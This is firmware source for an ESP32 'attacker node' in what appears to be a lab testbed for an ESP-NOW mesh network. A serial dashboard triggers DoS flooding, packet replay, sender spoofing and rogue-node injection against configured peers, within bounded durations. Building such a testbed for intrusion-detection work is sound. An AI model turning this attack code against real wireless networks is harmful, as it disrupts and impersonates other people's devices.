#include <Arduino.h>
#include <WiFi.h>
#include <esp_now.h>
#include <stdlib.h>
#include <string.h>
#include "../../firmware/common/MeshConfig.h"

// Five-board setup uses Node 5. Define ATTACKER_NODE_ID=3 only for the older
// three-board demo profile.
#ifndef ATTACKER_NODE_ID
#define ATTACKER_NODE_ID PLANNED_ATTACKER_ID
#endif
#define NODE_ID ATTACKER_NODE_ID

enum AttackMode { MODE_IDLE, MODE_DOS, MODE_REPLAY, MODE_SPOOFING, MODE_ROGUE_NODE };

static const uint32_t MIN_ATTACK_DURATION_MS = 1000;
static const uint32_t MAX_ATTACK_DURATION_MS = 300000;
static const uint32_t MIN_PACKET_INTERVAL_MS = 1;
static const uint32_t MAX_PACKET_INTERVAL_MS = 5000;
static const size_t COMMAND_BUFFER_SIZE = 128;

AttackMode currentMode = MODE_IDLE;
uint8_t attackTarget = GATEWAY_ID;
uint8_t spoofedSenderId = 2;
uint32_t packetIntervalMs = 10;
uint32_t attackEndsAtMs = 0;
uint32_t nextPacketAtMs = 0;
uint32_t currentSeqNum = 1;
uint32_t replaySeqNum = 1;
uint32_t lastStateReportMs = 0;
char commandBuffer[COMMAND_BUFFER_SIZE];
size_t commandLength = 0;
bool commandOverflow = false;

const char *modeName(AttackMode mode) {
    switch (mode) {
        case MODE_DOS: return "DOS";
        case MODE_REPLAY: return "REPLAY";
        case MODE_SPOOFING: return "SPOOFING";
        case MODE_ROGUE_NODE: return "ROGUE_NODE";
        default: return "IDLE";
    }
}

void reportState(const char *state, const char *message = "") {
    lastStateReportMs = millis();
    uint32_t remaining = currentMode == MODE_IDLE ? 0 : (uint32_t)(attackEndsAtMs - millis());
    Serial.printf(
        "{\"type\":\"ATTACKER_STATE\",\"state\":\"%s\",\"mode\":\"%s\",\"target\":%u,\"remaining_ms\":%lu,\"message\":\"%s\"}\n",
        state, modeName(currentMode), attackTarget, (unsigned long)remaining, message);
}

bool validTrustedTarget(uint8_t targetId) {
    return targetId >= 1 && targetId <= MAX_NODE_ID && targetId != NODE_ID &&
           mesh_macs[targetId][0] != 0x00 && mesh_macs[targetId][0] != 0xFF;
}

bool parseUnsigned(const char *value, uint32_t &out) {
    if (value == nullptr || *value == '\0' || *value == '-') return false;
    char *end = nullptr;
    unsigned long parsed = strtoul(value, &end, 10);
    if (end == value || *end != '\0' || parsed > UINT32_MAX) return false;
    out = (uint32_t)parsed;
    return true;
}

void stopAttack(const char *message = "Stopped by dashboard") {
    currentMode = MODE_IDLE;
    attackEndsAtMs = 0;
    nextPacketAtMs = 0;
    reportState("IDLE", message);
}

AttackMode parseMode(const char *name) {
    if (name == nullptr) return MODE_IDLE;
    if (strcmp(name, "DOS") == 0) return MODE_DOS;
    if (strcmp(name, "REPLAY") == 0) return MODE_REPLAY;
    if (strcmp(name, "SPOOFING") == 0) return MODE_SPOOFING;
    if (strcmp(name, "ROGUE_NODE") == 0) return MODE_ROGUE_NODE;
    return MODE_IDLE;
}

void rejectCommand(const char *reason) {
    Serial.printf("{\"type\":\"ATTACKER_STATE\",\"state\":\"ERROR\",\"mode\":\"%s\",\"message\":\"%s\"}\n",
                  modeName(currentMode), reason);
}

void processCommand(char *line) {
    char *save = nullptr;
    char *command = strtok_r(line, "|", &save);
    if (command == nullptr) return;

    if (strcmp(command, "STOP") == 0) {
        stopAttack();
        return;
    }
    if (strcmp(command, "STATUS") == 0) {
        reportState(currentMode == MODE_IDLE ? "IDLE" : "RUNNING");
        return;
    }
    if (strcmp(command, "START") != 0) {
        rejectCommand("Unknown command");
        return;
    }

    char *modeText = strtok_r(nullptr, "|", &save);
    char *targetText = strtok_r(nullptr, "|", &save);
    char *durationText = strtok_r(nullptr, "|", &save);
    char *intervalText = strtok_r(nullptr, "|", &save);
    char *spoofText = strtok_r(nullptr, "|", &save);
    uint32_t targetValue, durationValue, intervalValue, spoofValue;
    AttackMode requestedMode = parseMode(modeText);

    if (requestedMode == MODE_IDLE || !parseUnsigned(targetText, targetValue) ||
        !parseUnsigned(durationText, durationValue) || !parseUnsigned(intervalText, intervalValue) ||
        !parseUnsigned(spoofText, spoofValue)) {
        rejectCommand("Malformed attack command");
        return;
    }
    if (targetValue > UINT8_MAX || !validTrustedTarget((uint8_t)targetValue)) {
        rejectCommand("Target is not a configured peer");
        return;
    }
    if (durationValue < MIN_ATTACK_DURATION_MS || durationValue > MAX_ATTACK_DURATION_MS) {
        rejectCommand("Duration must be 1000..300000 ms");
        return;
    }
    if (intervalValue < MIN_PACKET_INTERVAL_MS || intervalValue > MAX_PACKET_INTERVAL_MS) {
        rejectCommand("Packet interval must be 1..5000 ms");
        return;
    }
    if (spoofValue < 1 || spoofValue > MAX_NODE_ID || spoofValue == NODE_ID ||
        mesh_macs[spoofValue][0] == 0x00 || mesh_macs[spoofValue][0] == 0xFF) {
        rejectCommand("Spoof identity must be a configured trusted node");
        return;
    }

    attackTarget = (uint8_t)targetValue;
    spoofedSenderId = (uint8_t)spoofValue;
    packetIntervalMs = intervalValue;
    currentMode = requestedMode;
    uint32_t now = millis();
    attackEndsAtMs = now + durationValue;
    nextPacketAtMs = now;
    replaySeqNum = currentSeqNum++;
    reportState("RUNNING", "Attack started by dashboard");
}

void readSerialCommands() {
    while (Serial.available() > 0) {
        char ch = (char)Serial.read();
        if (ch == '\r') continue;
        if (ch == '\n') {
            if (commandOverflow) {
                rejectCommand("Command too long");
            } else if (commandLength > 0) {
                commandBuffer[commandLength] = '\0';
                processCommand(commandBuffer);
            }
            commandLength = 0;
            commandOverflow = false;
            continue;
        }
        if (commandLength + 1 < COMMAND_BUFFER_SIZE) {
            commandBuffer[commandLength++] = ch;
        } else {
            commandOverflow = true;
        }
    }
}

void sendAttackPacket(uint8_t senderId, uint8_t targetId, uint32_t seqNum) {
    network_packet pkt = {};
    pkt.sender_id = senderId;
    pkt.target_id = targetId;
    pkt.seq_num = seqNum;
    pkt.packet_type = 0;
    pkt.ttl = INITIAL_TTL;
    for (int i = 0; i < 16; ++i) pkt.dummy_payload[i] = (uint8_t)((seqNum + i) & 0xFF);
    pkt.checksum = compute_packet_checksum(pkt);
    esp_now_send(mesh_macs[targetId], (uint8_t *)&pkt, sizeof(pkt));
}

void runSelectedAttack(uint32_t now) {
    if (currentMode == MODE_IDLE) return;
    if ((int32_t)(now - attackEndsAtMs) >= 0) {
        stopAttack("Selected duration completed");
        return;
    }
    if ((int32_t)(now - nextPacketAtMs) < 0) return;
    nextPacketAtMs = now + packetIntervalMs;

    switch (currentMode) {
        case MODE_DOS:
            sendAttackPacket(NODE_ID, attackTarget, currentSeqNum++);
            break;
        case MODE_REPLAY:
            sendAttackPacket(NODE_ID, attackTarget, replaySeqNum);
            break;
        case MODE_SPOOFING:
            sendAttackPacket(spoofedSenderId, attackTarget, currentSeqNum++);
            break;
        case MODE_ROGUE_NODE:
            // Node 5 is intentionally absent from MeshConfig's trusted MAC table.
            sendAttackPacket(NODE_ID, attackTarget, currentSeqNum++);
            break;
        default:
            break;
    }
}

void setup() {
    Serial.begin(115200);
    WiFi.mode(WIFI_STA);

    if (esp_now_init() != ESP_OK) {
        Serial.println("{\"type\":\"ATTACKER_STATE\",\"state\":\"ERROR\",\"message\":\"ESP-NOW init failed\"}");
        return;
    }

    for (int i = 1; i <= MAX_NODE_ID; ++i) {
        if (i == NODE_ID || mesh_macs[i][0] == 0xFF || mesh_macs[i][0] == 0x00) continue;
        esp_now_peer_info_t peerInfo = {};
        memcpy(peerInfo.peer_addr, mesh_macs[i], 6);
        peerInfo.channel = 0;
        peerInfo.encrypt = false;
        esp_now_add_peer(&peerInfo);
    }

    currentMode = MODE_IDLE;
    Serial.println("{\"type\":\"ATTACKER_STATE\",\"state\":\"READY\",\"mode\":\"IDLE\",\"message\":\"Waiting for dashboard command\"}");
}

void loop() {
    readSerialCommands();
    uint32_t now = millis();
    runSelectedAttack(now);
    if (currentMode != MODE_IDLE && now - lastStateReportMs >= 1000) reportState("RUNNING");
}
